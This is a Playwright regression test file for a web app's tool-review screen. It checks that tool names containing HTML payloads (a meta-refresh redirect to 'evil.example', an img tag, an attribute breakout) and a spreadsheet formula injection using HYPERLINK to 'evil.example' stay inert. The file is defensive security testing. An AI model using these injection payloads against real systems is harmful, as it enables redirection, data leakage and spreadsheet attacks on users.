// Privacy check, 1 Dec 2026: a tool name with markup, on a tool that needs a fix and has an unapproved Mission
// concern, reached the decision tile unescaped (3.0.2). Nothing a person types or opens from a file may become
// markup, make a request or move the page; and no name may start a new line in the copied summary.
const { test, expect } = require("@playwright/test");
const { fresh } = require("./helpers");

const PAY = [`<meta http-equiv=refresh content='0;url=https://evil.example/?`, `<img src=SC-MARKER-7f3a.png>`, `"><b data-pwn>x</b>`];
test("a markup name on a fix with a Mission concern stays text: no element, no request, no navigation", async ({ page }) => {
  const reqs = [];
  page.on("request", (r) => reqs.push(r.url()));
  await fresh(page);
  const start = page.url();
  await page.evaluate((PAY) => {
    state = blank(); state.mode = "own";
    const base = { owner: "Me", account: "Organisation", admins: "One person", depend: "Critical", data: "Personal", signin: "No", copy: "No", fits: "No", ai: "Yes", value: "Green" };
    state.tools = PAY.map((n) => Object.assign(fromLib({ name: n, k: "Software" }), base)).concat([Object.assign(fromLib({ name: "SC-MARKER-7f3a second tool", k: "Software" }), base)]);
    go(4);
    document.querySelectorAll("details").forEach((d) => (d.open = true));
  }, PAY);
  await page.waitForTimeout(300);
  expect(page.url()).toBe(start);
  expect(await page.locator("#view meta, #view img, [data-pwn]").count()).toBe(0);
  expect(reqs.filter((u) => /evil\.example|SC-MARKER/.test(u))).toEqual([]);
  // The names are shown as text.
  await expect(page.locator("#view")).toContainText("SC-MARKER-7f3a second tool");
});

test("no name, owner or next step starts a new line in the copied summary", async ({ page }) => {
  await fresh(page);
  const lines = await page.evaluate(() => {
    state = blank(); state.mode = "own";
    const bad = "Evil\n=HYPERLINK(\"http://evil.example/?\") @SUM(1)";
    state.tools = [Object.assign(fromLib({ name: bad, k: "Software" }), { owner: bad, next: bad, due: new Date(Date.now() + 5 * 864e5).toISOString().slice(0, 10), account: "Organisation", admins: "One person", depend: "Critical", data: "Personal", signin: "No", copy: "No", fits: "No", ai: "Yes", value: "Green" }),
      Object.assign(fromLib({ name: bad + " 2", k: "Software" }), { owner: "Office", account: "Organisation", admins: "One person", depend: "Critical", data: "Personal", signin: "Yes", recovery: "Yes", copy: "No", value: "Green" })];
    return board().replace(/\u2028/g, "\n").split("\n");
  });
  expect(lines.filter((l) => /^[=+\-@]/.test(l.trim()) && !/^- /.test(l))).toEqual([]);
});
